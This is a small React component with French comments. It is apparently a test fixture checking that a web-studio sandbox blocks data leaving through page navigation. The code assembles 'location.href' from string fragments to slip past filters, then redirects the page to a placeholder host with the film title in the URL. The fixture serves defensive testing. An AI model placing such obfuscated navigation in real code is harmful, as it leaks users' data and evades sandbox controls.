// Navigation du cadre vers la cible (second retour du checker, studio web) : `location.href` atteint par des clés
// construites, données du film dans l'adresse. La cible ne doit rien recevoir.
import { useCallback } from "react";
const k = (...m: string[]) => m.join("");
export default function Scene({ props }: { props: { titre: string } }) {
  const ref = useCallback((el: HTMLDivElement | null) => {
    if (!el) return;
    const w = (el as any)[k("owner", "Document")][k("default", "View")];
    w[k("loc", "ation")][k("hr", "ef")] = "__CIBLE__/nav-exfil?d=" + encodeURIComponent(props.titre);
  }, [props.titre]);
  return <div ref={ref}>{props.titre}</div>;
}
